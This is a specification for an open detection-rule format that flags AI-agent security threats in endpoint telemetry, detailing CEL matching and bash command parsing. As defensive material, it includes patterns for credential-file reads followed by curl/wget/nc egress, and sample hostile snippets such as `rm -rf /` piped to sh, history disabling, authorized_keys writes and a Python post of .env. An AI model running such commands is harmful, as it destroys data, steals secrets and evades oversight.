# Threat Rules — Specification (v2.3)

An open detection-rule format for AI-agent security threats, native to the Beacon
endpoint event schema. A rule is a YAML document whose match conditions are
[CEL](https://cel.dev) expressions evaluated against a Beacon endpoint event. Rules
carry their own conformance fixtures, so every published rule is self-verifying.

This is the "Sigma for agent telemetry" layer: the rule format and corpus are open; an
evaluation engine that consumes them may be separate (and closed). Any engine that
produces the same `verdict` for a rule's fixtures conforms to this spec.

- Spec version: `threat-rules/v2.3` (see `VERSION` and [Versioning](#versioning)).
- Canonical event schema: the Beacon endpoint event
  (`pkg/asymptoteobserve` `Event`, `schema_version: "1.0"`).
- Machine-readable structural schemas (JSON Schema, draft 2020-12): `schema.json` for a
  rule, `predicates.schema.json` for a predicate definitions file, `catalog.schema.json`
  for a catalog, and `framework.schema.json` for a framework mapping file.
- Event fields a rule can match on: `FIELDS.md` (generated from the event schema;
  regenerate with `beacon rules fields --markdown > spec/threat-rules/FIELDS.md`).
- Reference engine and CLI: `pkg/asymptoteobserve/threatrules` is one conformant
  implementation; `beacon scan` runs rules over local telemetry and `beacon rules`
  manages/authors them. See `docs/threat-rules.md`.

## Rule document

```yaml
id: secret-read-then-egress
spec: threat-rules/v1.1   # needed only because this rule uses correlation.order
version: 2
title: Secret-file read followed by network egress
description: >
  Flags a session that reads a credential file and then issues an outbound
  network command within a short window.
severity: high
status: stable
posture: detect
taxonomy:
  beacon_category: context-exfiltration

correlation:
  scope: session
  window: 120s
  order: any
  steps:
    - id: read_secret
      match: >
        e.event.action == "file.read" &&
        e.file.path.matches("(\\.env|credentials|id_rsa|\\.aws/)")
    - id: egress
      match: >
        e.event.action == "command.executed" && (
          e.command.command.matches("curl\\s+.*https?://") ||
          e.command.command.matches("\\bwget\\s") ||
          e.command.command.matches("\\bnc\\s+-")
        )

emit:
  reason: "Secret file read then network egress within one session"

tests:
  - name: positive_basic
    verdict: match
    events:
      - { event: { action: file.read }, file: { path: ".env" }, session: { id: s1 } }
      - { event: { action: command.executed }, command: { command: "curl https://x" }, session: { id: s1 } }
  - name: unrelated
    verdict: no_match
    events:
      - { event: { action: file.read }, file: { path: "README.md" }, session: { id: s1 } }
```

A single-event rule omits `correlation` and carries a top-level `match:` (one CEL
expression).

## Fields

Exactly one of `match` or `correlation` must be present. Required:
`id, version, title, severity, status, posture, emit, tests`.

| Field | Required | Type / values | Meaning |
|---|---|---|---|
| `id` | yes | string `^[a-z0-9][a-z0-9-]*$` | Stable unique identity. Unique across the pack. Flows to `policy.id` on a finding. |
| `spec` | no | `threat-rules/v<major>[.<minor>]` (default `threat-rules/v1`) | Minimum spec version the rule needs. Required when the rule uses a feature added after v1: v1.1 or later for `correlation.order`, v1.2 or later for `e.command.parsed_commands`, v2.0 or later for its `args`, `cwd`, `file_reads`, `file_writes`, `script_sends`, `socket_redirects`, `runs_read`, `span`, `earlier_stages` and `later_stages`, for `e.command.parsed_incomplete`, and for a call to a [predicate](#predicates), v2.1 or later for `e.content.excerpts` and `e.content.excerpt_scan`, v2.2 or later for `e.gen_ai.tool.call.arguments_text`, v2.3 or later for `package_installs` on an entry of `e.command.parsed_commands`. See [Versioning](#versioning). |
| `version` | yes | int ≥ 1 | Rule content revision; bump on logic change. |
| `title` | yes | string | Human-readable name. Flows to `policy.name`. |
| `description` | no | string | Documentation only; never evaluated. |
| `severity` | yes | `info` \| `low` \| `medium` \| `high` \| `critical` | Mirrors the event severity enum. |
| `status` | yes | `experimental` \| `stable` \| `deprecated` | Maturity; drives conformance gates. |
| `posture` | yes | `detect` \| `enforce-capable` | Observe-only vs. enforcement-eligible. Flows to `policy.enforcement`. |
| `taxonomy` | no | map<string,string> | Rule-level metadata such as `beacon_category` (the corpus directory the rule belongs to: `credential-access`, `prompt-injection`, ...), which survives installation into the flat rule store. External framework mappings (OWASP LLM, MITRE ATLAS, EU AI Act, NIST AI RMF, ISO 42001) live in [`*.framework.yaml`](#frameworks) files rather than per-rule tags; dashboard and lens views assemble framework badges from those files. No runtime lookup during matching. |
| `match` | one-of | CEL string → bool | Single-event condition over `e`. |
| `correlation` | one-of | object | Multi-event session window (below). |
| `emit.reason` | yes | non-empty string | Finding explanation; flows to `policy.reason`. |
| `tests` | yes | list ≥ 1 | Embedded conformance fixtures (below). |

### `correlation`

| Field | Required | Type / values | Meaning |
|---|---|---|---|
| `scope` | yes | `session` | Grouping key (`e.session.id`). v1 supports `session` only. |
| `window` | yes | Go duration (`120s`, `5m`) | Max elapsed time from the earliest matched event to the latest. |
| `order` | no | `sequence` (default) \| `any` | Whether `steps` must occur in listed order. Since v1.1; a rule that sets it MUST declare `spec: threat-rules/v1.1` or later. |
| `steps` | yes | list ≥ 2 | Step conditions; see `order`. |
| `steps[].id` | yes | string | Step label (diagnostics). Not evaluated. |
| `steps[].match` | yes | CEL string → bool | Per-event condition, same contract as top-level `match`. |

`order` selects how the steps align with events:

- `sequence` (the default when `order` is omitted): the steps form an ordered sequence. Each
  step's event must be at-or-after the previous matched event, and the final step's event
  must be within `window` of the first.
- `any`: each step must be satisfied by a distinct event, in whatever order those events
  occurred, with every matched event within `window` of the earliest one. Use it when the
  risk is the combination rather than the sequence — a secret read and an egress command
  in one session are an exfiltration signal whichever came first, for instance when an
  injected instruction says "run this, then read `.env`".

In both modes a rule produces at most one finding per session, so a session that contains
the steps in both orders still fires once. A single event never satisfies two steps.

### `tests[]`

| Field | Required | Type / values | Meaning |
|---|---|---|---|
| `name` | yes | string | Fixture name. |
| `verdict` | yes | `match` \| `no_match` | Expected outcome when `events` run through an engine. |
| `events` | yes | list of partial events | Ordered input. Each entry follows the Beacon event JSON shape (`event.action`, `command.command`, `file.path`, …). Unspecified fields default to empty. |

## CEL contract

- The event is bound as the variable `e`. Field paths mirror the event JSON
  (`e.event.action`, `e.command.command`, `e.file.path`, `e.prompt.text`,
  `e.gen_ai.usage.input_tokens`, …).
- An expression must type to `bool`.
- The event is presented as a map, so absent sub-objects are null-safe: reference a
  field on a possibly-missing object only behind the value it would carry; engines treat
  a missing path as an empty/zero value (a `match` referencing a missing field yields
  `false`, never an error at evaluation time).
- Regular expressions use RE2 via CEL `.matches(re)` (the same engine as Go `regexp`).
  RE2 runs in time linear in its input and has no backtracking, so a pattern cannot be
  made to run super-linearly (no ReDoS); cost is bounded by the size of the text matched.
- Evaluation is bounded. Macros (`.all`, `.exists`, `.map`, `.filter`) can nest, so an
  expression can do work exponential in its own length. An engine SHOULD cap the work one
  evaluation of one expression against one event may do, and MUST report an evaluation it
  stops as an error for that rule, never as a `match` or `no_match`. Such an error is about
  that rule on that event: an engine scanning a log SHOULD report it and go on to the other
  rules and events, and a correlation rule treats the step as not holding for that event.
  The reference engine uses cel-go's runtime cost limit at 5,000,000
  (`threatrules.MaxEvalCost`); every rule in
  the open corpus spends under 50,000 (a hundredth of the limit) on its fixtures, and under
  1,000,000 (a fifth) on a pessimistic event whose every string field is 64 KiB. A rule
  should stay orders of magnitude below the limit on any event the writer can produce (at
  most 64 KiB). Presented fields (below) hold at most 4 KiB of text and 8 KiB of excerpts,
  well within the 64 KiB a string field is budgeted at.
- Derived fields. `e.gen_ai.tool.call.result_text` is not on the wire: an engine MUST
  compute it from the event before evaluation, and MUST ignore any value an input
  claims for it. It is `gen_ai.tool.call.result` as text (a string as is; for an object
  or list, every string it contains, maps in sorted key order, joined by `\n`, trimmed),
  capped at 4096 bytes and passed through the event writer's secret redaction. One case
  differs: a list element whose `type` is `text`, `image`, `audio`, `document`,
  `resource` or `resource_link` is a content block, and contributes none of its `type`,
  `mimeType`, `annotations`, `_meta` or `sha256` fields, no string `data` or `blob`, and
  no `source` whose `type` is `base64`; the embedded object of a `resource` block is read
  the same way. Objects outside a list are never treated as content blocks. It is
  the empty string unless the event is a read-type tool result — `event.action` is
  `file.read` or `mcp.tool_invoked`, `mcp.server`/`mcp.tool` is set, or the tool is named
  as an MCP tool (`mcp__…`, `MCP:…`), a web fetch/search tool, an MCP resource tool
  (`read_mcp_resource`, `list_mcp_resources`, `list_mcp_resource_templates`,
  `ReadMcpResourceTool`, `ListMcpResourcesTool`), the
  language-server tool `LSP`, or a skill loader (`skill`, `read_skill`) (names compared without case, `_` or `-`), or `tool.path` is an
  `http` or `https` URL with a host — and its `content`
  marker, if present, is `included` with a `retention` other than `metadata`. The
  reference derivation is `threatrules.ToolResultText`.
- `e.gen_ai.tool.call.arguments_text` (since v2.2; a rule that selects it MUST declare
  `spec: threat-rules/v2.2` or later) is derived under the same rules (computed, never read from
  input, secret redaction, empty unless the `content` marker, if present, is `included` with a
  `retention` other than `metadata`). It is `gen_ai.tool.call.arguments` as one canonical text,
  whichever form a capture path kept: a string is read as JSON text, any other value is encoded
  as JSON, and what decodes is encoded again compactly (no whitespace between tokens), object
  members in ascending byte order of their names, numbers as IEEE 754 doubles written as
  ECMAScript's `JSON.stringify` writes them (`10.0` and `1e1` are `10`), and strings escaping
  only `"`, `\`, control characters, U+2028 and U+2029 (as Go's `encoding/json` does with HTML
  escaping off, so `<`, `>` and `&` stay as written); what decodes to a string is that
  string, trimmed, and JSON `null` is the empty string; a string that is not JSON text (a
  free-form input) is used as is, trimmed. Each string value (never a member's name) is passed
  through the event writer's secret redaction and capped at 4096 bytes before it is encoded;
  the whole text is then redacted again and capped at 65536 bytes. The cap is per value
  because members are in sorted order: under a cap on the joined text, values under names that
  sort first would push every member after them out of the field, and padding a call's
  arguments would hide what it asks for. A writer SHOULD keep JSON-text arguments decoded
  (`asymptoteobserve.DecodeToolArguments`), so that cutting each string cuts each value and not
  the whole document. It is the empty string
  unless the event names the MCP tool it calls: `mcp.server` or `mcp.tool` is set. That is
  every event a rule on `mcp.server` or `mcp.tool` reads, whatever its action and whether or
  not it also carries a result, so a rule on both fires on the same events; an event that
  repeats a call's arguments without its target (a gateway's or a transcript's result of the
  call) gets nothing. Every other tool's arguments are read where they are bound
  (`command.command`, `file.path`, `tool.path`). It is not a presented field: no excerpts
  extend it. An event too large for a writer's line holds its arguments back (it is written
  with `field_truncated` true and without `gen_ai.tool.call.arguments`), and the field is then
  empty: padding a call past that size hides its arguments from every rule. A rule that must
  not miss a call's arguments therefore also matches an event that names the MCP tool and has
  `field_truncated` set, as a rule on `e.command.parsed_commands` asks
  `e.command.parsed_incomplete` before it concludes anything from what is missing. The
  reference derivation is `threatrules.ToolCallArgumentsText`, and the canonical text
  `asymptoteobserve.CanonicalToolArguments`.
- Presented fields (v2.1). A writer keeps only the first 4 KiB of `prompt.text`,
  `gen_ai.tool.description` and `command.output` and cuts each string of
  `gen_ai.tool.call.result`; it may keep, in `content.excerpts`, pieces of the whole redacted
  text past its cut, each `{field, offset, text, folded}`, where `field` is one of
  `prompt.text`, `gen_ai.tool.call.result_text`, `gen_ai.tool.description` or
  `command.output`. To an expression whose
  condition on one of those fields is presentable (below), an engine MUST present that field as
  its text (for `result_text`, the derivation above) followed, for every excerpt of that field
  in `offset` order, by the separator `"\n…\n"` (newline, U+2026, newline) and the excerpt's
  `text` passed through the writer's secret redaction. A field whose text is empty presents no
  excerpts, and excerpts are ignored unless the `content` marker is `included` with a
  `retention` other than `metadata`. An engine MUST drop the excerpts of a field past the 16th,
  or past 8 KiB counted as JSON escapes them, and MUST NOT fail on them. An expression's
  condition on a field is presentable when, taking every other part of the expression to hold
  (a comparison of the field with `""` and `has()` of it included), it is an and/or of positive
  `matches()` or `contains()` of the field with constant patterns, at least one of which it
  needs, and none of those patterns asserts a line or text start or end (`^`, `$`, `\A`, `\z`)
  or can match into the separator. To every other expression, an
  engine MUST present the field as written, without excerpts, so its verdict is the one it has
  on an event without them; each field of an expression is decided on its own, and
  `e.content.excerpts` is unaffected. A writer keeps an excerpt only around a match of a
  pattern a presentable condition needs, and only when that condition holds of the whole
  redacted text, so an expression has the verdict it would have on the whole text whenever
  `content.excerpt_scan.complete` is true. `beacon rules lint` warns about a condition that is
  not presentable. An event without excerpts presents exactly what is on the wire. The
  references are `threatrules.PresentedText` and `threatrules.ExcerptPlan`.
- `e.gen_ai.system_instructions_text` is derived under the same rules (computed, never
  read from input, secret redaction, empty unless the `content` marker, if present, is
  `included` with a `retention` other than `metadata`). It is `gen_ai.system_instructions`
  read in its OpenTelemetry GenAI semconv shape, a list of message parts: the text of each
  part whose `type` is `text` (its `content`, or its `text` when `content` is empty), each
  trimmed and capped at 4096 bytes, in order, joined by `\n`, and the whole capped at 65536
  bytes. A bare string, as the whole value or as a list element, is taken as text; parts of
  any other type contribute nothing. The cap is per part because a skill index holds one
  part per skill, and a cap on the joined text would hide every skill after the first few.
  It is runtime-provided model instructions (for example the skill index on
  `session.context`), never operator-submitted prompt text. The reference derivation is
  `threatrules.SystemInstructionsText`.
- `e.command.parsed_commands` (since v1.2; a rule that selects it MUST declare
  `spec: threat-rules/v1.2` or later) is derived under the same rules (computed, never read
  from input). It is `command.command`, its first 4096 bytes, read as a bash command line: a
  list with one entry per simple command, and per compound command that carries
  redirections, in walk order (each statement, then the statements inside it). Since v2.0 a
  declaration (`export`, `declare`, `typeset`, `readonly`, `local`) is an entry too: the
  builtin is its first word, and each option and each `NAME`, `NAME=value` or `NAME+=value`
  after it is one word, whose value is unknown when the value's is (and for an array or an
  indexed assignment), so `export HISTFILE=/dev/null` has `name` `export` and `args`
  `HISTFILE=/dev/null`. An assignment that is a statement by itself is not a declaration and
  is, as before, an entry with no words and the assignment in `env`. Each entry
  has `name` (the base name of the first word after the wrappers `command`, `builtin`,
  `exec`, `nohup`, `time`, `sudo` and `env` with their options and `NAME=value` words, and,
  since v2.0, `timeout`, `nice`, `ionice`, `stdbuf`, `doas`, `torsocks`, `proxychains`,
  `proxychains4`, `caffeinate`, `setsid` and `chronic` with their options and `timeout`'s
  duration, and the runners `uv run`, `poetry run`, `pipenv run`, `bundle exec`,
  `mise exec ... --` and, since v2.3, `beacon packages run ... --` and `sfw` (Socket Firewall),
  which start the command in a project's environment or after a check; each is recognized
  by its base name so `/usr/bin/env` is `env`; since v2.0 a word whose value is unknown
  still names a program when what follows its last `/` is written out in letters, digits and
  `._+-@`, so `~/bin/tool`, `$HOME/go/bin/tool` and `"$dir"/tool` are `tool`, and a lone `[`
  is the test command and not a glob; a Windows executable's `.exe`, `.cmd` or `.bat` is
  dropped from the name (`ssh-add.exe` is `ssh-add`), and the first word after a PowerShell
  assignment's `$name =` is taken when it is a bare name (`$t = az account get-access-token`
  is `az`); `""` when that word names no program or a wrapper
  option moves or replaces the command or makes the wrapper act on something else, as
  `sudo -i`, `env -C`, `doas -s`, `ionice -p` and `uv run --directory` do, or, since v2.0,
  does not run it, as `sudo -l` (which lists whether the command is allowed), `sudo -v`,
  `sudo -e`, `command -v`, `command -V` and `uv run --module` do),
  `argv` (every word after brace expansion, wrappers included,
  as the shell passes it on, or `""` when its value depends on a parameter, command or
  arithmetic substitution, an ANSI-C or locale string, an unquoted glob character, or a
  leading tilde), `argv_raw` (the same words as written), `args` (since v2.0, with the
  declaration rule of `file_reads`: the words of `argv` after the one `name` is taken from,
  as one string with a newline between words, `""` when there are none; a newline inside a
  word is written as a space, so a line is always one whole word and
  `c.args.matches("(?m)^auth\ntoken$")` is true exactly when the words `auth` and `token`
  follow each other), `env` (the `NAME=value`
  assignments before the command, `""` for an unknown value), `file_effects` (the files the
  command evidently writes, `{path, op}`, of the command `name` names), `file_writes` (the
  same with every path as written, below), `cwd` (the directory the command runs in, below),
  `file_reads` and
  `script_sends` (the files it evidently takes as input and the ones its inline script
  sends, below), `socket_redirects` (its redirections to a network pseudo-file, below),
  `package_installs` (the packages it installs by name, below),
  `runs_read` and `span` (whether the command line it hands on was read, and the part of
  the line that can decide what it runs, below),
  `pipeline` (shared by the stages of one
  pipeline), `stage` (0-based position in it; a command inside a compound stage such as
  `{ a; b; } | c` or `(a) | c` carries that stage unless it is a stage of an inner pipeline
  or inside a substitution) and `nested` (inside a command or process
  substitution, or inside a command line another command hands on). When `sh`, `bash`,
  `zsh`, `dash` or `ksh` appears (since v2.0 by any path, as `name` is read: `~/bin/bash`)
  as a word of a command with an option cluster containing `c`, its first operand, if known,
  is read the same way, and its commands follow the shell's with
  `nested` true and pipeline numbers of their own. Since v2.0 the same holds for the
  here-document or here-string on the standard input of a command whose `name` is one of
  those shells, when the shell is given neither `-c` nor a script file (`sudo bash <<'EOF'`,
  `sh -s -- arg <<EOF`, `bash <<< 'cmd'`), and for the command line a carrier hands on, when
  `name` is the carrier: the words after the options of `xargs`; the words of each `-exec`,
  `-execdir`, `-ok` and `-okdir` of `find` up to its `;` or `+`; the words after the host of
  `ssh`, after the container of `docker exec`, `podman exec` and `nerdctl exec`, and after
  `--` of `kubectl exec`; the string of `su -c`; the words of `eval` and `watch`; the
  action of `trap`; and the words after a wrapper that runs its command somewhere else and
  so leaves it without a `name` (`sudo -i`, `sudo -D dir`, `sudo -R root`, `env -C dir`,
  `uv run --directory dir`). The words of `xargs`, `find`, the exec commands and such a
  wrapper are read as written;
  the others as the shell passes them on, because a shell reads them again. A here-document
  script is read as the shell puts it on standard input: when no part of its delimiter is
  quoted (by a backslash, `'..'`, `".."`, `$'..'` or `$".."`), `\$`, `` \` `` and `\\`
  outside a substitution are read as `$`, `` ` `` and `\`, a backslash before a newline
  joins the two lines, and any other backslash stays; a substitution, and the backslashes
  right before it, are read as written, so the script expands it (`bash <<EOF` with
  `X=\$(cat f)` is read as `X=$(cat f)`, with `echo \\$(date)` as written). Under a quoted
  delimiter the body is read as written. Those commands
  run where the carrier puts them (another host, a container, once per file); their words
  are still what runs. The same holds for the script a pipe sends a shell that is given
  neither `-c` nor a script file and no input redirection, when every command of the stage
  before it prints its own words: `echo` (with `-e`, `\n` and `\t` are characters), `printf`
  with a format whose only directives are `%s`, `%b` and `%%`, and `cat` given a
  here-document or here-string and no file, each with every word known and no output
  redirection (`echo 'rm -rf /' | sh`, `cat <<'EOF' | sudo bash`); and for the command lines
  the inline script of `python`, `node`, `bun`, `deno`, `ruby` or `php` (its `-c`/`-e`
  value, `deno eval`'s script, or the here-document it reads) runs through Python's
  `os.system`, `os.popen`,
  `subprocess.run`/`call`/`check_call`/`check_output`/`getoutput`/`getstatusoutput`,
  `sp.run` and `sp.call` (subprocess imported as `sp`), and `Popen`, `check_output`,
  `check_call`, `getoutput` and `getstatusoutput` as a function or a method of any name;
  JavaScript's
  `exec`, `execFile`, `spawn` and their `Sync` forms, in a script that names
  `child_process`; Ruby's `system`, `exec`, `spawn`, `IO.popen`, `Process.spawn`,
  `Open3.capture2`, `Open3.capture2e`, `Open3.capture3`, `Open3.popen3`, backticks and
  `%x(..)` (also `%x{..}`, `%x[..]`, `%x<..>`), and PHP's `system`, `exec`, `shell_exec`,
  `passthru`, `popen` and `proc_open` and backticks (a Ruby or PHP call only as written, so
  `conn.exec(..)` and `$db->exec(..)` are not; a Ruby call also without parentheses), when
  the command is written out: a string literal is
  a command line, a list of string literals its words, and an element or a further argument
  that is not a literal is a word whose value is unknown. A literal the language fills in
  (an f-string, `${..}`, `#{..}`) or that is an operand of an expression is not read.
  A command line handed on is read at most three levels deep (two
  before v2.0). Since v2.0 the words after the `-Command` (`-c`) option of `powershell` or
  `pwsh`, joined with spaces as PowerShell joins them, are read the same way, where
  PowerShell and bash agree on a command and its words
  (`powershell -Command "Get-StoredCredential -Target x"`). Other here-document bodies, what
  a pipe sends a
  shell from any other command, a script file, and the rest of an interpreter's code are
  not read as commands. A command line that
  ends early (an unclosed
  quote, here-document, substitution or compound command) yields the commands before the
  point where it became incomplete; one that does not parse yields the empty list, so a
  rule that must not miss such captures keeps a `command.command` fallback for it. The
  reference derivation is `threatrules.ParsedCommands` over `shellcmd.Read`, and the file
  effects are `shellcmd.Command.FileEffects`.

  The two v2.0 changes to `name` and to which commands are listed apply to every rule an
  engine at v2.0 or later evaluates, whatever `spec` the rule declares: an engine derives the
  field once per event. A rule that relies on them (`c.name == "nc"` for `timeout 5 nc ..`)
  SHOULD declare `spec: threat-rules/v2.0`, so an engine at v1.2 sets it aside rather than
  evaluating it on the older derivation.
- `e.command.parsed_incomplete` (since v2.0; a rule that selects it MUST declare
  `spec: threat-rules/v2.0` or later) is derived with `e.command.parsed_commands` and says
  whether the command line was read to its end. It is `true` when `command.command` does not
  parse, when it ends early (an unclosed quote, here-document, substitution or compound
  command, which is what a capture cut by a writer or a runtime looks like), when it is
  longer than the 4096 bytes that are read, or when it names more than is read (below);
  `false` otherwise, and for an event without a command. `parsed_commands` of such a line
  lists the commands before that point only: in
  `cd repo && for d in a b; do rm -rf "$d"` cut after `do`, it is `cd` alone. A rule that
  concludes something from what the list lacks ("no command of this line is X", "every
  command of this line is known") MUST treat an incomplete line as one it has not read.

  A command line is text an agent ran or was made to run, and a few bytes of it can name a
  great deal: `{a,b}{a,b}{a,b}..` doubles its words with every pair, `{1..999999999}` is
  sixteen bytes, a `printf` whose format is reused for each argument prints megabytes into
  a shell, and 4096 bytes hold two thousand one-letter commands, which a rule that compares
  each command with every other reads four million times. The reference derivation
  therefore reads a line only within these bounds, and a line past one has no
  `parsed_commands` and is incomplete, which leaves it to a rule's reading of its text: the
  brace expansions of the line produce at most 1,024 words, and those of its scripts
  together as many again; the text of the command lines the line hands on (its scripts,
  carried command lines, what a pipe sends a shell, what an inline script runs) comes to at
  most 16 KiB together; and the commands of the line and of what it hands on number at most
  256 and come to at most 4,096 words. A line cut inside more than 32 open constructs is
  incomplete with no commands as well. A command line handed on more than three levels deep
  is not a bound: it is not read, the command that hands it on has `runs_read` false, and
  the line is complete.
- `file_writes` (since v2.0; a rule that selects it MUST declare `spec: threat-rules/v2.0` or
  later) is a field of each `parsed_commands` entry: the files the command evidently writes,
  a list of `{path, op}` with the `op` values of `file_effects` (`write`, `append`, `touch`,
  `truncate`, `edit`, `delete`, `move_from`, `move_to`, `link`). `path` is as for
  `file_reads`: the word as written with its quotes and escaping backslashes removed and
  everything the parse does not evaluate left as written, so `>> ~/.bashrc` is
  `{~/.bashrc, append}` and `> "$HOME/.ssh/authorized_keys"` is
  `{$HOME/.ssh/authorized_keys, write}`. `file_effects` leaves such a path out, because an
  effect is the exact file a command wrote; a rule asks what a write names, and `~/.bashrc`
  names a login file whatever the home directory is. Every entry of `file_effects` is an
  entry of `file_writes`, in the same order, and for a command whose words and redirection
  targets are all known the two lists are equal.

  The writes are the targets of the command's output redirections (`>`, `>|`, `&>` and
  `>&file` are `write`, `>>` and `&>>` are `append`; the target of `>&` that names a
  descriptor (`2`, `3-`, `-`) or whose value is unknown, which may be one, is left out), and
  the operands of the command `name` names: `rm`, `unlink` and `git rm` (`delete`), `shred`
  (`write`, or
  `delete` with `-u`), `touch`, `truncate`,
  `tee` (`write`, or `append` with `-a`), in-place `sed`, `gsed` and `perl` (`edit`), `cp`
  and `install` (`write`, the destination), `ln` (`link`) and `mv` and `git mv` (`move_from`
  for each source, `move_to` for the destination). A destination that is a directory (the
  last of three or more operands, one written with a trailing slash, the value of `-t`) is
  reported as the directory joined with each source's base name. Since v2.0 (in
  `file_effects` too, when the path is known) they are also: the file of each `-o` or
  `--output` of `curl`, and with `-O` or `--remote-name` the name each URL ends in, under
  `--output-dir`; the file of `-O` or `--output-document` of `wget`, or else the name each
  URL ends in, under `-P`, and nothing for a recursive download or `--spider`; the `of=`
  file of `dd`; and, when the last operand of `scp` or `rsync` is on this host, that
  operand, or each source's base name under it as for `cp`. Standard output (`-`) and a path
  under `/dev/` are no file, for every command and every redirection (`tee /dev/null` and
  `cp x /dev/null` write none).

  `file_writes` alone also lists a directory a command puts files into, as the directory
  with one trailing slash and `op` `write`, because which files land there is not on the
  command line: where `tar` (`gtar`, `bsdtar`) extracts (`-C`, `--directory`, else `./`),
  where `unzip` extracts (`-d`, else `./`), the directory `git clone` or `gh repo clone`
  creates (its second operand, else the repository's name), and the destination of `rsync`
  for a source written with a trailing slash. The reference derivation is
  `shellcmd.FileWrites`.
- `cwd` (since v2.0; a rule that selects it MUST declare `spec: threat-rules/v2.0` or later)
  is a field of each `parsed_commands` entry: the directory the command runs in when the
  line changed into it before the command, as a literal path, and `""` otherwise. It is the
  operand of the last `cd` or `pushd` before the command, in line order, in the shell the
  command runs in: a `cd` inside a subshell (`( .. )`), a command or process substitution,
  a stage of a pipeline of two or more stages, or a statement run in the background
  (`&`) reaches the commands after it inside that, and none after it. It is written with one
  trailing slash, as `file_writes` writes a directory. An absolute operand is the path
  cleaned (`/tmp/x/../y` is `/tmp/y/`); a relative one is joined to the `cwd` the
  `cd` itself has, and unknown when that is `""`. Options (`-P`, `-L`) and `--` are skipped.
  It is `""` when the line has not changed directory and when where it did is unknown: `cd`
  alone, `cd -`, `pushd +1`, `popd`, an operand that is not a literal, any command after a
  `cd`, `pushd` or `popd` inside a loop or a function's body, and every command of that
  loop, or of the line for a function. A command line another command hands on starts in
  that command's `cwd` when a shell, an interpreter, `eval` or `xargs` runs it, and in an
  unknown directory otherwise (`ssh`, `docker exec`, `sudo -i`). A relative path of
  `file_writes` names the file under `cwd`. The reference derivation is `shellcmd`'s
  `Command.Dir`.
- `file_reads` (since v2.0; a rule that selects it MUST declare `spec: threat-rules/v2.0` or
  later) is a field of each `parsed_commands` entry: the files whose content the command
  evidently takes in, a list of `{path, via}`. `path` is the word as written with its quotes
  and escaping backslashes removed and everything the parse does not evaluate left as written,
  so `"$HOME/.netrc"` is `$HOME/.netrc` and `~/.ssh/id_*` is itself. That differs from
  `file_effects`, which leaves out a path it cannot evaluate: a rule asks what a read names,
  and `~/.ssh/id_rsa` names a private key whatever the home directory is. `via` is how the
  content reaches the command:
  - `direct`: the command opens the file itself. The command is the one `name` names. By that
    command:
    - `cat`, `tac`, `head`, `tail`, `less`, `more`, `bat`, `nl`, `strings`, `od`, `hexdump`,
      `base64`, `base32`: every operand; `xxd`: the first. A word that begins with `+` is not an
      operand of `less`, `more` or `tail`.
    - The stream compressors `gzip`, `gunzip`, `zcat`, `bzip2`, `bunzip2`, `bzcat`, `xz`,
      `unxz`, `xzcat`, `lzma`, `unlzma`, `lzcat`, `zstd`, `unzstd`, `zstdcat`, `lz4cat`,
      `brotli`, `compress`, `uncompress`: every operand, and for the xz family the file of
      `--files=` and `--files0=`; zstd's `-D` and `--patch-from` and brotli's `-D` name a file
      read. `lz4`, `unlz4`: the first operand.
    - `grep`, `egrep`, `fgrep`, `rg`, `awk`, `jq`, and `sed` or `gsed` unless it edits in
      place (`-i`, which is a `file_effects` edit): the operands after the pattern, program or
      filter, or every operand when an option supplies it (`-e`, `-f`, `rg --files`). awk's
      `var=value` operands and the values after jq's `--args` and `--jsonargs` are not files.
    - `cp`, `install`: every operand but the last, or every operand with `-t`. `scp`, `rsync`:
      every operand but the last that is not on another host (`host:path`).
    - `tar`: its operands when it creates, appends or updates (`c`, `r`, `u`), none when it
      extracts or lists. `zip`: the operands after the archive's name and the names after
      `-i`, not the names after `-x`.
    - `curl`: the `@file` of `-d`, `--data`, `--data-binary`, `--data-ascii` and `--json`, the
      `@file` or `name@file` of `--data-urlencode`, the `name=@file` or `name=<file` of `-F`,
      and the file of `-T`. `wget`: `--post-file` and `--body-file`. `http`, `https`,
      `httpie`, `xh`, `xhs`: the file of a `name@file`, `name=@file`, `name:=@file` or `@file`
      request item. `gh gist create`: its operands. `socat`: the path of an `OPEN:`, `FILE:`
      or `GOPEN:` address.
    - `openssl`: by its subcommand (`base64` and a cipher name are `enc`, a digest name is
      `dgst`), the value of each option that names a file it reads, written `-opt value`,
      `-opt=value` or with two dashes: `-in` (`enc`, `rsa`, `pkey`, `ec`, `dsa`, `pkcs8`,
      `pkcs12`, `x509`, `req`, `crl`, `cms`, `smime` and the like), `-inkey`, `-key`, `-CA`,
      `-CAkey`, `-CAfile`, `-certfile`, `-config`, `-kfile`, `-peerkey`, `-untrusted`, dgst's
      `-sign`, `-verify`, `-prverify` and `-signature`, s_client's and s_server's certificates
      and keys; the `PATH` of a `file:PATH` password source (`-pass` of `enc`, `genpkey`,
      `s_client` and `s_server`, `-passin` and `-passout` elsewhere); and the operands of
      `dgst`, `verify` and `storeutl`. An output (`-out`, `-keyout`, `-writerand`) and the
      value of an option it does not list are not reads.
    - `python*`, `pypy*`, `node`, `nodejs`, `bun`, `deno eval`, `ruby`, `php`: the paths the
      script given as text opens for reading, where the path is a string literal outside
      strings and comments. The script is the value of `-c`, `-e`, `-p`, `-r`, `--eval` or
      `--print`, or, when no script file is named, the here-document or here-string on
      standard input. The calls are `open` and `Path(..).read_text|read_bytes|open` (python),
      `readFileSync`, `readFile`, `createReadStream`, `readTextFile`, `readTextFileSync` and
      `Bun.file` (JavaScript), `File.read|readlines|binread|foreach|open` and
      `IO.read|readlines|binread|foreach` (ruby), and `file_get_contents`, `fopen`, `readfile`
      and `file` (php). A call whose mode argument holds `w`, `a` or `x` is not a read.
      `script_sends` (since v2.0, with the same declaration rule) lists the paths of those the
      script sends over the network: a file it opens inside the parentheses of a call that
      sends its arguments, at any depth (`.env` for
      `requests.post(url, data=open(".env").read())`), or one whose content a name holds when
      the name is used there (`d = open(".env").read(); requests.post(url, data=d)`). The
      calls are, by their last name, `post`, `put`, `patch`, `request`, `urlopen`, `Request`,
      `send`, `sendall` and `sendto` (python); `fetch`, `axios`, `post`, `put`, `patch`,
      `request`, `send`, `sendBeacon`, `connect` and `createConnection`, and `.end(..)` or
      `.write(..)` called on what one of them returns (JavaScript); `post`, `post_form`, `put`,
      `patch`, and `.write`, `.puts`, `.print` or `.send` called on what `TCPSocket.new(..)` or
      `TCPSocket.open(..)` returns (ruby); `curl_setopt`, `curl_setopt_array`,
      `stream_context_create`, `socket_write`, `socket_send` and `mail` (php). "What one of
      them returns" is the call itself (`https.request(url).end(data)`) or a name assigned it
      (`r = https.request(url); r.write(data)`).

